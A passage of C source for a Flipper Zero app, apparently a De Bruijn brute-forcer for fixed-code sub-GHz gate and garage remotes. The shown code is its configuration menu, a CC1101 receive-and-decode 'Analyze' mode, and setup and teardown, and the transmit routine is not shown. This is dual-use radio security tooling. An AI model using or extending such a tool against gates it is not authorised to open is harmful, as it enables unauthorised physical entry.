            app->n_idx = (uint8_t)(n - N_MIN);
            app->is_dialer = false;
        }
        refresh_config_items(app);
        view_dispatcher_switch_to_view(app->vd, ViewConfig);
        return true;
    }
    return false;
}

static void start_analyze(App* app) {
    app->rxlen = 0;
    app->rx_elapsed_ms = 0;
    app->found_valid = false;
    app->found_decoded = false;
    app->found_rolling_decoded = false;
    app->found_proto[0] = 0;
    if(app->found_fff) {
        flipper_format_free(app->found_fff);
        app->found_fff = NULL;
    }

    with_view_model(
        app->an_view,
        AnModel * m,
        {
            m->phase = AnPhaseListening;
            m->freq = FREQS[app->freq_idx];
            m->pulses = 0;
        },
        true);
    view_dispatcher_switch_to_view(app->vd, ViewAnalyze);

    /* Auto-select external CC1101 when present, else internal. */
    app->rx_device = radio_device_loader_set(NULL, SubGhzRadioDeviceTypeExternalCC1101);
    if(!app->rx_device) {
        FURI_LOG_E(TAG, "no radio device");
        with_view_model(app->an_view, AnModel * m, { m->phase = AnPhaseError; }, true);
        return;
    }

    subghz_devices_reset(app->rx_device);
    subghz_devices_idle(app->rx_device);
    subghz_devices_load_preset(
        app->rx_device,
        FuriHalSubGhzPresetCustom,
        (uint8_t*)subghz_device_cc1101_preset_ook_650khz_async_regs);
    subghz_devices_set_frequency(app->rx_device, FREQS[app->freq_idx]);
    subghz_devices_flush_rx(app->rx_device);

    app->an_env = subghz_environment_alloc();
    subghz_environment_set_protocol_registry(app->an_env, (void*)&subghz_protocol_registry);
    app->an_rx = subghz_receiver_alloc_init(app->an_env);
    subghz_receiver_set_filter(app->an_rx, SubGhzProtocolFlag_Decodable);
    subghz_receiver_set_rx_callback(app->an_rx, an_decode_cb, app);
    app->an_worker = subghz_worker_alloc();
    subghz_worker_set_overrun_callback(
        app->an_worker, (SubGhzWorkerOverrunCallback)subghz_receiver_reset);
    subghz_worker_set_pair_callback(
        app->an_worker, (SubGhzWorkerPairCallback)subghz_receiver_decode);
    subghz_worker_set_context(app->an_worker, app->an_rx);
    subghz_worker_start(app->an_worker);

    subghz_devices_start_async_rx(app->rx_device, an_rx_cb, app);
    app->rx_running = true;
    notification_message(app->notif, &sequence_blink_start_cyan);
    furi_timer_start(app->an_timer, furi_ms_to_ticks(200));
}

static void config_enter_cb(void* ctx, uint32_t index) {
    App* app = ctx;
    if(index == ITEM_START_INDEX)
        start_transmission(app);
    else if(index == ITEM_ANALYZE_INDEX)
        start_analyze(app);
}

static bool nav_cb(void* ctx) {
    App* app = ctx;
    view_dispatcher_stop(app->vd);
    return false;
}

static void build_config(App* app) {
    VariableItem* item;

    item = variable_item_list_add(app->config, "Preset", PRESET_COUNT, cfg_preset_cb, app);
    variable_item_set_current_value_index(item, app->preset_idx);
    variable_item_set_current_value_text(item, PRESETS[app->preset_idx].name);

    app->it_freq = variable_item_list_add(app->config, "Frequency MHz", FREQ_COUNT, cfg_freq_cb, app);
    variable_item_set_current_value_index(app->it_freq, app->freq_idx);
    variable_item_set_current_value_text(app->it_freq, FREQ_LABELS[app->freq_idx]);

    app->it_enc = variable_item_list_add(app->config, "Encoding", ENC_COUNT, cfg_enc_cb, app);
    variable_item_set_current_value_index(app->it_enc, app->enc_idx);
    variable_item_set_current_value_text(app->it_enc, ENC_LABELS[app->enc_idx]);

    app->it_n = variable_item_list_add(app->config, "Code length N", N_COUNT, cfg_n_cb, app);
    variable_item_set_current_value_index(app->it_n, app->n_idx);
    set_n_text(app->it_n, app->n_idx);

    app->it_tes = variable_item_list_add(app->config, "te short us", TES_SHORT_COUNT, cfg_tes_cb, app);
    variable_item_set_current_value_index(app->it_tes, app->tes_idx);
    variable_item_set_current_value_text(app->it_tes, TES_SHORT_LBL[app->tes_idx]);

    app->it_tel = variable_item_list_add(app->config, "te long us", TES_LONG_COUNT, cfg_tel_cb, app);
    variable_item_set_current_value_index(app->it_tel, app->tel_idx);
    variable_item_set_current_value_text(app->it_tel, TES_LONG_LBL[app->tel_idx]);

    item = variable_item_list_add(app->config, "Passes", PASS_COUNT, cfg_passes_cb, app);
    variable_item_set_current_value_index(item, app->passes_idx);
    variable_item_set_current_value_text(item, PASS_LABELS[app->passes_idx]);

    variable_item_list_add(app->config, "Analyze RX >>", 1, NULL, app);
    variable_item_list_add(app->config, "Start >>", 1, NULL, app);

    variable_item_list_set_enter_callback(app->config, config_enter_cb, app);
}

static App* app_alloc(void) {
    App* app = malloc(sizeof(App));
    memset(app, 0, sizeof(App));

    /* defaults: Custom, 433.92, PWM, N=12, te 350/700, passes=3 */
    app->preset_idx = 0;
    app->freq_idx = 0;
    app->enc_idx = 0;
    app->n_idx = 12 - N_MIN;
    app->tes_idx = idx_of_u32(TES_SHORT, TES_SHORT_COUNT, 350);
    app->tel_idx = idx_of_u32(TES_LONG, TES_LONG_COUNT, 700);
    app->passes_idx = 2;

    app->gui = furi_record_open(RECORD_GUI);
    app->notif = furi_record_open(RECORD_NOTIFICATION);

    app->vd = view_dispatcher_alloc();
    view_dispatcher_set_event_callback_context(app->vd, app);
    view_dispatcher_set_navigation_event_callback(app->vd, nav_cb);

    app->config = variable_item_list_alloc();
    build_config(app);
    view_dispatcher_add_view(app->vd, ViewConfig, variable_item_list_get_view(app->config));

    app->tx_view = view_alloc();
    view_set_context(app->tx_view, app);
    view_allocate_model(app->tx_view, ViewModelTypeLocking, sizeof(TxModel));
    view_set_draw_callback(app->tx_view, tx_draw_cb);
    view_set_input_callback(app->tx_view, tx_input_cb);
    view_dispatcher_add_view(app->vd, ViewTx, app->tx_view);

    app->an_view = view_alloc();
    view_set_context(app->an_view, app);
    view_allocate_model(app->an_view, ViewModelTypeLocking, sizeof(AnModel));
    view_set_draw_callback(app->an_view, an_draw_cb);
    view_set_input_callback(app->an_view, an_input_cb);
    view_dispatcher_add_view(app->vd, ViewAnalyze, app->an_view);

    app->rxbuf = malloc(sizeof(GatePulse) * RX_BUF_PULSES);
    app->timer = furi_timer_alloc(tx_timer_cb, FuriTimerTypePeriodic, app);
    app->an_timer = furi_timer_alloc(an_timer_cb, FuriTimerTypePeriodic, app);

    return app;
}

static void app_free(App* app) {
    furi_timer_stop(app->timer);
    furi_timer_stop(app->an_timer);
    an_stop_rx(app);
    if(app->found_fff) flipper_format_free(app->found_fff);
    furi_timer_free(app->timer);
    furi_timer_free(app->an_timer);
    txl_free(app);
    free(app->rxbuf);

    view_dispatcher_remove_view(app->vd, ViewConfig);
    view_dispatcher_remove_view(app->vd, ViewTx);
    view_dispatcher_remove_view(app->vd, ViewAnalyze);
    variable_item_list_free(app->config);
    view_free(app->tx_view);
    view_free(app->an_view);
    view_dispatcher_free(app->vd);

    furi_record_close(RECORD_NOTIFICATION);
    furi_record_close(RECORD_GUI);
    free(app);
}

int32_t gate_debruijn_app(void* p) {
    UNUSED(p);
    subghz_devices_init();
    App* app = app_alloc();
    view_dispatcher_attach_to_gui(app->vd, app->gui, ViewDispatcherTypeFullscreen);
    view_dispatcher_switch_to_view(app->vd, ViewConfig);
    view_dispatcher_run(app->vd);
    app_free(app);
    subghz_devices_deinit();
    return 0;
}
